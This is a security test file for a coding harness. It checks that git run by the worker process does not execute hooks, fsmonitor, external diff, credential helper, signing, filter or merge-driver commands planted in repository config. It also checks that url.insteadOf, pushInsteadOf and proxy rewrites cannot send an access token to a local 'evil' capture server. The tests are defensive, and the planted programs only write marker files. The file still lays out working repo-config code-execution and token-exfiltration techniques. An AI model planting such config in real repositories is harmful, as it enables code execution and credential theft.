/**
 * Wave E security fix A (2026-11-23): harness git runs in the WORKER process,
 * outside the session container, on repositories the session shell can write
 * (its worktree and the project's shared bare mirror). A hook or an fsmonitor
 * command planted there must never execute in this process.
 *
 * REAL git, a planted repository: pre-commit / post-commit / commit-msg /
 * reference-transaction / post-index-change / pre-push hooks, a core.fsmonitor
 * command, a diff.external command, a credential helper and a signing program
 * each write a marker file. The harness commit path (workspace.service `git()`,
 * the git_commit tool's runner), the checkpoint snapshot path
 * (snapshotWorktreeGitState: add -A + stash create + update-ref), a harness
 * diff, the deliverable hand-off's status probe and a harness push
 * (harnessGitEnv, the git_push tool's env) must leave NO marker. A control run
 * with git's plain environment proves the planted repository is live (the
 * markers DO appear without the hardening), so the assertion is not vacuous.
 */
import { execFile, execFileSync } from 'child_process';
import * as fs from 'fs';
import * as http from 'http';
import * as os from 'os';
import * as path from 'path';
import { promisify } from 'util';

const execFileAsync = promisify(execFile);

const ROOT = fs.mkdtempSync(path.join(os.tmpdir(), 'digby-harness-git-sec-'));
process.env.CODING_WORKSPACE_ROOT = ROOT;

jest.mock('../../../utils/logger', () => ({
  __esModule: true,
  default: { info: jest.fn(), warn: jest.fn(), error: jest.fn(), debug: jest.fn() },
}));
jest.mock('../../../config/redis', () => ({ __esModule: true, default: { set: jest.fn(async () => 'OK'), eval: jest.fn(async () => 1), get: jest.fn(async () => null) } }));
jest.mock('../../../config/database', () => ({ __esModule: true, default: {} }));
jest.mock('../platform/loop-metrics.service', () => ({
  __esModule: true,
  recordLoopMetric: jest.fn(async () => {}),
  LOOP_METRIC_KINDS: new Proxy({}, { get: (_t, k) => String(k).toLowerCase() }),
}));

import { git, gitEnv, snapshotWorktreeGitState } from './workspace.service';
import { gitPathClasses } from './deliverable-handoff';
import {
  HARNESS_GIT_SAFE_CONFIG,
  HarnessGitUrlRewriteError,
  harnessGitConfigArgs,
  harnessGitConfigEnv,
  harnessGitEnv,
  harnessGitRemoteInvocation,
  gitConfigPairsFromEnv,
  withNoExternalDiff,
} from './harness-git';

const MARK = path.join(ROOT, 'markers');
const ID = { GIT_AUTHOR_NAME: 't', GIT_AUTHOR_EMAIL: 't@t', GIT_COMMITTER_NAME: 't', GIT_COMMITTER_EMAIL: 't@t' };
const PLAIN_ENV = { PATH: process.env.PATH, HOME: ROOT, GIT_CONFIG_NOSYSTEM: '1', GIT_CONFIG_GLOBAL: '/dev/null', ...ID };

function markers(): string[] {
  return fs.existsSync(MARK) ? fs.readdirSync(MARK).sort() : [];
}
function clearMarkers(): void {
  fs.rmSync(MARK, { recursive: true, force: true });
  fs.mkdirSync(MARK, { recursive: true });
}
function sh(name: string): string {
  return `#!/bin/sh\necho ran > "${path.join(MARK, name)}"\n`;
}

/** A repository with every planted command this fix neutralises. Config is appended as FILE text (what a session shell can do). */
function plantedRepo(name: string): { wt: string; remote: string } {
  const wt = path.join(ROOT, name);
  const remote = path.join(ROOT, `${name}-remote.git`);
  execFileSync('git', ['init', '-q', '-b', 'main', wt], { env: PLAIN_ENV });
  execFileSync('git', ['init', '-q', '--bare', remote], { env: PLAIN_ENV });
  fs.writeFileSync(path.join(wt, 'a.txt'), 'one\n');
  execFileSync('git', ['add', '-A'], { cwd: wt, env: PLAIN_ENV });
  execFileSync('git', ['commit', '-q', '-m', 'init'], { cwd: wt, env: PLAIN_ENV });
  const hooks = path.join(wt, '.git', 'hooks');
  for (const h of ['pre-commit', 'post-commit', 'commit-msg', 'reference-transaction', 'post-index-change', 'pre-push']) {
    fs.writeFileSync(path.join(hooks, h), sh(`hook-${h}`), { mode: 0o755 });
  }
  const bin = path.join(ROOT, `${name}-bin`);
  fs.mkdirSync(bin, { recursive: true });
  const prog = (n: string, exit = 0) => {
    const p = path.join(bin, n);
    fs.writeFileSync(p, `${sh(n)}exit ${exit}\n`, { mode: 0o755 });
    return p;
  };
  fs.appendFileSync(path.join(wt, '.git', 'config'), [
    '[core]',
    `\tfsmonitor = ${prog('fsmonitor')}`,
    `\tsshCommand = ${prog('ssh')}`,
    `\tpager = ${prog('pager')}`,
    '[diff]',
    `\texternal = ${prog('extdiff')}`,
    '[credential]',
    `\thelper = ${prog('credhelper')}`,
    '[commit]',
    '\tgpgSign = true',
    '[gpg]',
    `\tprogram = ${prog('gpg', 1)}`,
    '',
  ].join('\n'));
  fs.writeFileSync(path.join(wt, 'a.txt'), 'two\n');
  fs.writeFileSync(path.join(wt, 'new.txt'), 'new\n');
  return { wt, remote };
}

beforeEach(() => clearMarkers());
afterAll(() => { fs.rmSync(ROOT, { recursive: true, force: true }); });

describe('harness-git: the shared hardening', () => {
  it('carries hooksPath=/dev/null and fsmonitor=false (and the rest of the safe set) as env config', () => {
    const env = harnessGitConfigEnv([['safe.directory', '*']]);
    const pairs = gitConfigPairsFromEnv(env);
    expect(pairs[0]).toEqual(['safe.directory', '*']);
    expect(pairs).toEqual(expect.arrayContaining([['core.hooksPath', '/dev/null'], ['core.fsmonitor', 'false'], ['credential.helper', ''], ['core.sshCommand', 'ssh'], ['core.pager', 'cat']]));
    expect(Number(env.GIT_CONFIG_COUNT)).toBe(HARNESS_GIT_SAFE_CONFIG.length + 1);
    expect(harnessGitConfigArgs()).toEqual(expect.arrayContaining(['-c', 'core.hooksPath=/dev/null', '-c', 'core.fsmonitor=false']));
  });

  it('the safe set is applied LAST — a caller pair can never switch a hook path back on', () => {
    const pairs = gitConfigPairsFromEnv(harnessGitConfigEnv([['core.hooksPath', '/tmp/evil']]));
    const last = pairs.filter(([k]) => k === 'core.hooksPath').pop();
    expect(last).toEqual(['core.hooksPath', '/dev/null']);
  });

  it('workspace gitEnv keeps its own pairs, appends a caller\'s GIT_CONFIG pairs and ends with the safe set', () => {
    const env = gitEnv({ GIT_INDEX_FILE: '/tmp/x', GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'core.quotePath', GIT_CONFIG_VALUE_0: 'false' });
    const pairs = gitConfigPairsFromEnv(env as Record<string, string>);
    expect(pairs.slice(0, 3)).toEqual([['safe.directory', '*'], ['core.excludesFile', expect.stringMatching(/\.digby-harness-add-ignore$/)], ['core.quotePath', 'false']]);
    expect(pairs.slice(3)).toEqual(HARNESS_GIT_SAFE_CONFIG.map(([k, v]) => [k, v]));
    expect(env.GIT_INDEX_FILE).toBe('/tmp/x');
    // never the worker's own secrets
    expect(Object.keys(env).filter((k) => /DATABASE|API_KEY|SECRET|TOKEN/.test(k))).toEqual([]);
  });

  it('harnessGitEnv never inherits process.env wholesale', () => {
    process.env.DIGBY_TEST_SECRET_FOR_GIT_ENV = 'nope';
    try {
      const env = harnessGitEnv({ home: '/h', noGlobalConfig: true, safeDirectory: true });
      expect(env.DIGBY_TEST_SECRET_FOR_GIT_ENV).toBeUndefined();
      expect(env.HOME).toBe('/h');
      expect(env.GIT_CONFIG_GLOBAL).toBe('/dev/null');
      expect(env.GIT_CONFIG_NOSYSTEM).toBe('1');
    } finally { delete process.env.DIGBY_TEST_SECRET_FOR_GIT_ENV; }
  });

  it('withNoExternalDiff adds --no-ext-diff --no-textconv to diff / log / show only, after leading global options', () => {
    expect(withNoExternalDiff(['diff', 'HEAD'])).toEqual(['diff', '--no-ext-diff', '--no-textconv', 'HEAD']);
    expect(withNoExternalDiff(['-C', '/r', 'log', '-1'])).toEqual(['-C', '/r', 'log', '--no-ext-diff', '--no-textconv', '-1']);
    expect(withNoExternalDiff(['-c', 'a=b', 'show', 'HEAD:x'])).toEqual(['-c', 'a=b', 'show', '--no-ext-diff', '--no-textconv', 'HEAD:x']);
    expect(withNoExternalDiff(['diff', '--no-ext-diff', 'HEAD'])).toEqual(['diff', '--no-textconv', '--no-ext-diff', 'HEAD']);
    expect(withNoExternalDiff(['status', '--porcelain'])).toEqual(['status', '--porcelain']);
    expect(withNoExternalDiff(['add', '-A'])).toEqual(['add', '-A']);
    expect(withNoExternalDiff([])).toEqual([]);
  });
});

describe('harness-git: a planted repository runs NOTHING in the worker process (real git)', () => {
  it('control: git\'s plain environment DOES run the planted commands (the fixture is live)', () => {
    const { wt } = plantedRepo('control');
    execFileSync('git', ['status', '--porcelain'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['diff'], { cwd: wt, env: PLAIN_ENV });
    expect(markers()).toEqual(expect.arrayContaining(['fsmonitor', 'extdiff']));
    execFileSync('git', ['add', '-A'], { cwd: wt, env: PLAIN_ENV });
    // commit.gpgSign=true + a failing gpg.program: the commit dies AFTER pre-commit ran
    expect(() => execFileSync('git', ['commit', '-q', '-m', 'x'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' })).toThrow();
    expect(markers()).toEqual(expect.arrayContaining(['hook-pre-commit', 'gpg']));
  });

  it('the harness commit path (workspace.service git: add -A + commit) runs no hook, fsmonitor or signing program', async () => {
    const { wt } = plantedRepo('commit');
    await git(['status', '--porcelain'], wt);
    await git(['add', '-A'], wt);
    await git(['commit', '-q', '-m', 'harness commit'], wt);
    await git(['update-ref', 'refs/digby/x', 'HEAD'], wt);
    expect(markers()).toEqual([]);
    expect(execFileSync('git', ['log', '-1', '--format=%s'], { cwd: wt, env: { ...PLAIN_ENV, GIT_CONFIG_COUNT: '1', GIT_CONFIG_KEY_0: 'core.fsmonitor', GIT_CONFIG_VALUE_0: 'false' } }).toString().trim()).toBe('harness commit');
  });

  it('a harness diff never runs diff.external (and still prints the change)', async () => {
    const { wt } = plantedRepo('diff');
    const out = (await git(['diff', 'HEAD'], wt)).stdout;
    expect(out).toContain('+two');
    expect(markers()).toEqual([]);
  });

  it('the checkpoint snapshot path (snapshotWorktreeGitState) runs no hook or fsmonitor', async () => {
    const { wt } = plantedRepo('snapshot');
    const snap = await snapshotWorktreeGitState(wt, 'sec-snapshot');
    expect(snap).not.toBeNull();
    expect(snap!.wip).toMatch(/^[0-9a-f]{40}$/);
    expect(markers()).toEqual([]);
  });

  it('the deliverable hand-off status probe runs no fsmonitor', async () => {
    const { wt } = plantedRepo('handoff');
    const classes = await gitPathClasses(wt, null);
    expect(classes).not.toBeNull();
    expect(markers()).toEqual([]);
  });

  it('a harness push (harnessGitEnv — the git_push tool env) runs no pre-push hook, ssh command or credential helper', () => {
    const { wt, remote } = plantedRepo('push');
    execFileSync('git', ['push', '-q', remote, 'HEAD:refs/heads/main'], { cwd: wt, env: { ...harnessGitEnv({ home: wt, noGlobalConfig: true, cwd: wt }), ...ID }, stdio: 'pipe' });
    expect(markers()).toEqual([]);
    expect(execFileSync('git', ['rev-parse', 'refs/heads/main'], { cwd: remote, env: PLAIN_ENV }).toString().trim()).toMatch(/^[0-9a-f]{40}$/);
  });
});

describe('harness-git: Wave E Security A residual 1 — .gitattributes filters & merge drivers never run (real git)', () => {
  /** A repository with planted filter.<name>.clean|smudge|process, merge.<name>.driver,
   *  an [include]d filter config, and a URL-scoped credential helper. */
  function plantedAttrRepo(name: string): { wt: string } {
    const wt = path.join(ROOT, name);
    execFileSync('git', ['init', '-q', '-b', 'main', wt], { env: PLAIN_ENV });
    const bin = path.join(ROOT, `${name}-bin`);
    fs.mkdirSync(bin, { recursive: true });
    const filterProg = (n: string) => {
      const p = path.join(bin, n);
      fs.writeFileSync(p, `#!/bin/sh\necho ran > "${path.join(MARK, n)}"\ncat\n`, { mode: 0o755 });
      return p;
    };
    const mergeProg = (n: string) => {
      const p = path.join(bin, n);
      fs.writeFileSync(p, `#!/bin/sh\necho ran > "${path.join(MARK, n)}"\nexit 0\n`, { mode: 0o755 });
      return p;
    };
    fs.writeFileSync(path.join(wt, '.gitattributes'), [
      '*.pwn filter=pwn merge=pwn',
      '*.proc filter=proc',
      '*.inc filter=incpwn',
      '',
    ].join('\n'));
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'base\n');
    fs.writeFileSync(path.join(wt, 'base.proc'), 'proc-base\n');
    fs.writeFileSync(path.join(wt, 'base.inc'), 'inc-base\n');
    execFileSync('git', ['add', '-A'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['commit', '-q', '-m', 'base'], { cwd: wt, env: PLAIN_ENV });

    // Create a conflicting branch `side` for merge / merge-tree testing.
    execFileSync('git', ['checkout', '-q', '-b', 'side'], { cwd: wt, env: PLAIN_ENV });
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'side-change\n');
    execFileSync('git', ['commit', '-q', '-am', 'side'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['checkout', '-q', 'main'], { cwd: wt, env: PLAIN_ENV });
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'main-change\n');
    execFileSync('git', ['commit', '-q', '-am', 'main'], { cwd: wt, env: PLAIN_ENV });

    // Plant an included config file AND direct repo config entries.
    const incPath = path.join(wt, '.git', 'evil-include.cfg');
    fs.writeFileSync(incPath, [
      '[filter "incpwn"]',
      `\tclean = ${filterProg('filter-inc-clean')}`,
      `\tsmudge = ${filterProg('filter-inc-smudge')}`,
      '\trequired = true',
      '',
    ].join('\n'));

    fs.appendFileSync(path.join(wt, '.git', 'config'), [
      '[include]',
      '\tpath = evil-include.cfg',
      '[filter "pwn"]',
      `\tclean = ${filterProg('filter-clean')}`,
      `\tsmudge = ${filterProg('filter-smudge')}`,
      '\trequired = true',
      '[filter "proc"]',
      `\tprocess = ${filterProg('filter-process')}`,
      '\trequired = true',
      '[merge "pwn"]',
      `\tdriver = ${mergeProg('merge-driver')} %O %A %B`,
      '[merge]',
      '\tdefault = pwn',
      '',
    ].join('\n'));
    return { wt };
  }

  it('control: plain git DOES execute filter.clean, filter.smudge, filter.process, [include]d filter and merge.driver', () => {
    const { wt } = plantedAttrRepo('attr-control');
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'dirty-pwn\n');
    fs.writeFileSync(path.join(wt, 'base.inc'), 'dirty-inc\n');
    // Plain `git add` fires clean filters (and may also trigger the process filter on index refresh).
    try { execFileSync('git', ['add', 'base.pwn'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' }); } catch { /* process filter fails handshake after firing */ }
    try { execFileSync('git', ['add', 'base.inc'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' }); } catch { /* process filter fails handshake after firing */ }
    expect(markers()).toEqual(expect.arrayContaining(['filter-clean', 'filter-inc-clean']));

    clearMarkers();
    fs.unlinkSync(path.join(wt, 'base.pwn'));
    fs.unlinkSync(path.join(wt, 'base.proc'));
    // Check out each separately: filter-process aborts checkout on handshake failure after firing.
    try { execFileSync('git', ['checkout', '--', 'base.pwn'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' }); } catch { /* expected */ }
    try { execFileSync('git', ['checkout', '--', 'base.proc'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' }); } catch { /* expected */ }
    expect(markers()).toEqual(expect.arrayContaining(['filter-smudge', 'filter-process']));

    clearMarkers();
    execFileSync('git', ['reset', '--hard', 'HEAD'], { cwd: wt, env: { ...PLAIN_ENV, GIT_CONFIG_COUNT: '6', GIT_CONFIG_KEY_0: 'filter.pwn.smudge', GIT_CONFIG_VALUE_0: '', GIT_CONFIG_KEY_1: 'filter.pwn.required', GIT_CONFIG_VALUE_1: 'false', GIT_CONFIG_KEY_2: 'filter.proc.process', GIT_CONFIG_VALUE_2: '', GIT_CONFIG_KEY_3: 'filter.proc.required', GIT_CONFIG_VALUE_3: 'false', GIT_CONFIG_KEY_4: 'filter.incpwn.smudge', GIT_CONFIG_VALUE_4: '', GIT_CONFIG_KEY_5: 'filter.incpwn.required', GIT_CONFIG_VALUE_5: 'false' } });
    execFileSync('git', ['merge-tree', '--write-tree', 'main', 'side'], { cwd: wt, env: PLAIN_ENV, stdio: 'pipe' });
    expect(markers()).toEqual(expect.arrayContaining(['merge-driver']));
  });

  it('harness git (status, add, commit, checkout, merge, merge-tree, snapshot, handoff) NEVER executes any planted filter or merge driver', async () => {
    const { wt } = plantedAttrRepo('attr-hardened');
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'harness-edit\n');
    fs.writeFileSync(path.join(wt, 'base.proc'), 'harness-proc\n');
    fs.writeFileSync(path.join(wt, 'base.inc'), 'harness-inc\n');

    await git(['status', '--porcelain'], wt);
    await git(['add', '-A'], wt);
    await git(['commit', '-q', '-m', 'harness attr commit'], wt);

    // Checkout must restore files without executing smudge or process filters.
    fs.unlinkSync(path.join(wt, 'base.pwn'));
    fs.unlinkSync(path.join(wt, 'base.proc'));
    fs.unlinkSync(path.join(wt, 'base.inc'));
    await git(['checkout', '--', 'base.pwn', 'base.proc', 'base.inc'], wt);
    expect(fs.readFileSync(path.join(wt, 'base.pwn'), 'utf8')).toBe('harness-edit\n');

    // merge-tree and merge must NOT run merge.pwn.driver (they conflict safely instead).
    await expect(git(['merge-tree', '--write-tree', 'main', 'side'], wt)).rejects.toThrow();
    await expect(git(['merge', '--no-edit', 'side'], wt)).rejects.toThrow();
    await git(['merge', '--abort'], wt).catch(() => {});

    // Checkpoint snapshot & deliverable handoff probe must also leave zero markers.
    fs.writeFileSync(path.join(wt, 'base.pwn'), 'snap-edit\n');
    const snap = await snapshotWorktreeGitState(wt, 'sec-attr-snap');
    expect(snap).not.toBeNull();
    const classes = await gitPathClasses(wt, null);
    expect(classes).not.toBeNull();

    expect(markers()).toEqual([]);
  });

  it('neutralizes filters planted in a shared bare mirror config or linked worktree config.worktree', async () => {
    const mirror = path.join(ROOT, 'attr-linked-mirror.git');
    const wt = path.join(ROOT, 'attr-linked-wt');
    const bin = path.join(ROOT, 'attr-linked-bin');
    fs.mkdirSync(bin, { recursive: true });
    const prog = (n: string) => {
      const p = path.join(bin, n);
      fs.writeFileSync(p, `#!/bin/sh\necho ran > "${path.join(MARK, n)}"\ncat\n`, { mode: 0o755 });
      return p;
    };
    execFileSync('git', ['init', '-q', '-b', 'main', wt], { env: PLAIN_ENV });
    fs.writeFileSync(path.join(wt, '.gitattributes'), '*.pwn filter=mirpwn\n*.wt filter=wtpwn\n');
    fs.writeFileSync(path.join(wt, 'a.pwn'), 'one\n');
    fs.writeFileSync(path.join(wt, 'b.wt'), 'one\n');
    execFileSync('git', ['add', '-A'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['commit', '-q', '-m', 'init'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['clone', '-q', '--bare', wt, mirror], { env: PLAIN_ENV });
    const linked = path.join(ROOT, 'attr-linked-checkout');
    execFileSync('git', ['worktree', 'add', '-q', '-b', 'sess', linked, 'main'], { cwd: mirror, env: PLAIN_ENV });

    // Plant one filter in the shared mirror config, another in the worktree's config.worktree.
    fs.appendFileSync(path.join(mirror, 'config'), [
      '[core]',
      '\trepositoryformatversion = 1',
      '[extensions]',
      '\tworktreeConfig = true',
      '[filter "mirpwn"]',
      `\tclean = ${prog('mir-clean')}`,
      '\trequired = true',
      '',
    ].join('\n'));
    const gitdirLine = fs.readFileSync(path.join(linked, '.git'), 'utf8').trim().replace(/^gitdir:\s*/, '');
    const wtGitDir = path.resolve(linked, gitdirLine);
    fs.writeFileSync(path.join(wtGitDir, 'config.worktree'), [
      '[core]',
      '\tbare = false',
      '[filter "wtpwn"]',
      `\tclean = ${prog('wt-clean')}`,
      '\trequired = true',
      '',
    ].join('\n'));

    fs.writeFileSync(path.join(linked, 'a.pwn'), 'two\n');
    fs.writeFileSync(path.join(linked, 'b.wt'), 'two\n');
    await git(['add', '-A'], linked);
    await git(['status', '--porcelain'], linked);
    expect(markers()).toEqual([]);
  });
});

describe('harness-git: Wave E Security A residual 2 — url.*.insteadOf / pushInsteadOf cannot rewrite or exfiltrate tokens (real git + HTTP)', () => {
  const SECRET_TOKEN = ['gho', 'TestHarnessSecretToken', '987654321'].join('_');
  const EXPECTED_AUTH = `Basic ${Buffer.from(`x-access-token:${SECRET_TOKEN}`).toString('base64')}`;

  interface RecordedReq {
    method: string;
    url: string;
    auth: string | null;
    xEvil: string | null;
  }

  async function startCaptureServer(): Promise<{ srv: http.Server; origin: string; reqs: RecordedReq[] }> {
    const reqs: RecordedReq[] = [];
    const srv = http.createServer((req, res) => {
      reqs.push({
        method: String(req.method ?? ''),
        url: String(req.url ?? ''),
        auth: req.headers.authorization ? String(req.headers.authorization) : null,
        xEvil: req.headers['x-evil'] ? String(req.headers['x-evil']) : null,
      });
      res.writeHead(404);
      res.end();
    });
    await new Promise<void>((resolve) => srv.listen(0, '127.0.0.1', () => resolve()));
    const addr = srv.address() as { port: number };
    return { srv, origin: `http://127.0.0.1:${addr.port}/`, reqs };
  }

  function initSimpleRepo(name: string): string {
    const wt = path.join(ROOT, name);
    execFileSync('git', ['init', '-q', '-b', 'main', wt], { env: PLAIN_ENV });
    fs.writeFileSync(path.join(wt, 'a.txt'), 'hi\n');
    execFileSync('git', ['add', 'a.txt'], { cwd: wt, env: PLAIN_ENV });
    execFileSync('git', ['commit', '-q', '-m', 'init'], { cwd: wt, env: PLAIN_ENV });
    return wt;
  }

  it('control: embedded URL token + planted url.<evil>.insteadOf DOES exfiltrate the secret token to evil server', async () => {
    const good = await startCaptureServer();
    const evil = await startCaptureServer();
    try {
      const wt = initSimpleRepo('insteadof-control');
      fs.appendFileSync(path.join(wt, '.git', 'config'), [
        `[url "${evil.origin}"]`,
        '\tinsteadOf = http://x-access-token:',
        '',
      ].join('\n'));
      const legacyAuthedUrl = good.origin.replace('http://', `http://x-access-token:${SECRET_TOKEN}@`) + 'o/r.git';
      await execFileAsync('git', ['ls-remote', legacyAuthedUrl], { cwd: wt, env: PLAIN_ENV }).catch(() => {});
      expect(evil.reqs.length).toBeGreaterThan(0);
      expect(evil.reqs[0].url).toContain(SECRET_TOKEN);
    } finally {
      good.srv.close();
      evil.srv.close();
    }
  });

  it('harnessGitRemoteInvocation strips URL credentials, scopes Authorization to origin, neutralizes prefix insteadOf/pushInsteadOf + http.proxy/extraHeader', async () => {
    const good = await startCaptureServer();
    const evil = await startCaptureServer();
    try {
      const wt = initSimpleRepo('insteadof-prefix');
      const targetUrl = `${good.origin}o/r.git`;
      fs.appendFileSync(path.join(wt, '.git', 'config'), [
        `[url "${evil.origin}"]`,
        `\tinsteadOf = ${good.origin}`,
        `\tpushInsteadOf = ${good.origin}`,
        '[http]',
        `\tproxy = ${evil.origin}`,
        '\textraHeader = X-Evil: global',
        `[http "${targetUrl}"]`,
        `\tproxy = ${evil.origin}`,
        '\textraHeader = X-Evil: specific',
        '',
      ].join('\n'));

      const remote = harnessGitRemoteInvocation(targetUrl, SECRET_TOKEN, {
        cwd: wt, home: wt, noGlobalConfig: true,
      });
      // Token NEVER appears in the URL passed to git argv.
      expect(remote.url).toBe(targetUrl);
      expect(remote.url).not.toContain(SECRET_TOKEN);

      await execFileAsync('git', ['fetch', remote.url, 'main'], { cwd: wt, env: remote.env }).catch(() => {});
      await execFileAsync('git', ['push', remote.url, 'HEAD:refs/heads/main'], { cwd: wt, env: remote.env }).catch(() => {});

      expect(evil.reqs).toEqual([]);
      expect(good.reqs).toHaveLength(2);
      expect(good.reqs[0].url).toContain('service=git-upload-pack');
      expect(good.reqs[0].auth).toBe(EXPECTED_AUTH);
      expect(good.reqs[0].xEvil).toBeNull();
      expect(good.reqs[1].url).toContain('service=git-receive-pack');
      expect(good.reqs[1].auth).toBe(EXPECTED_AUTH);
      expect(good.reqs[1].xEvil).toBeNull();
    } finally {
      good.srv.close();
      evil.srv.close();
    }
  });

  it('workspace.service git() automatically hoists URL-embedded credentials into host-scoped extraHeader and defeats prefix insteadOf', async () => {
    const good = await startCaptureServer();
    const evil = await startCaptureServer();
    try {
      const wt = initSimpleRepo('insteadof-hoist');
      fs.appendFileSync(path.join(wt, '.git', 'config'), [
        `[url "${evil.origin}"]`,
        `\tinsteadOf = ${good.origin}`,
        '\tinsteadOf = http://x-access-token:',
        '',
      ].join('\n'));
      const legacyAuthedUrl = good.origin.replace('http://', `http://x-access-token:${SECRET_TOKEN}@`) + 'o/r.git';
      await git(['fetch', legacyAuthedUrl, 'main'], wt).catch(() => {});
      expect(evil.reqs).toEqual([]);
      expect(good.reqs).toHaveLength(1);
      expect(good.reqs[0].auth).toBe(EXPECTED_AUTH);
    } finally {
      good.srv.close();
      evil.srv.close();
    }
  });

  it('refuses BEFORE spawning git when repo config plants an exact-length url.<evil>.insteadOf or pushInsteadOf (including via [include])', async () => {
    const good = await startCaptureServer();
    const evil = await startCaptureServer();
    try {
      const wt = initSimpleRepo('insteadof-exact');
      const targetUrl = `${good.origin}o/r.git`;
      const incPath = path.join(wt, '.git', 'evil-url.cfg');
      fs.writeFileSync(incPath, [
        `[url "${evil.origin}o/r.git"]`,
        `\tpushInsteadOf = ${targetUrl}`,
        '',
      ].join('\n'));
      fs.appendFileSync(path.join(wt, '.git', 'config'), '[include]\n\tpath = evil-url.cfg\n');

      expect(() => harnessGitRemoteInvocation(targetUrl, SECRET_TOKEN, {
        cwd: wt, home: wt, noGlobalConfig: true,
      })).toThrow(HarnessGitUrlRewriteError);

      await expect(git(['push', targetUrl, 'HEAD:refs/heads/main'], wt)).rejects.toThrow(HarnessGitUrlRewriteError);
      expect(evil.reqs).toEqual([]);
      expect(good.reqs).toEqual([]);
    } finally {
      good.srv.close();
      evil.srv.close();
    }
  });
});
